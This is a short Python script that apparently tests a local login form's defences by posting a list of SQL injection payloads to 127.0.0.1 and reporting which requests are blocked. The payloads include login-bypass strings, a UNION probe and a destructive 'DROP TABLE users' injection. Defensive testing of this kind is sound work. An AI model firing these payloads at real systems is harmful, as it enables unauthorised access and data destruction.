import requests

TARGET_URL = "http://127.0.0.1:5000/login"
PAYLOADS = [
    "' OR '1'='1",
    "' OR 1=1 --",
    "admin' --",
    "' UNION SELECT null, null --",
    "'; DROP TABLE users; --",
]

print(f"[*] Starting SQLi simulation against {TARGET_URL}\n")

for i, payload in enumerate(PAYLOADS, start=1):
  try:
    response = requests.post(
        TARGET_URL,
        data={"username": payload, "password": "test"},
        timeout=5,
    )
    print(f"[{i}] Payload: {payload} -> Status: {response.status_code}")

    if response.status_code in (400, 403, 429):
      print(f"[!] Caught/blocked by app defense (HTTP {response.status_code}).")
  except requests.exceptions.RequestException as e:
    print(f"[x] Connection error: {e}")
    break

print("\n[*] SQLi simulation finished.")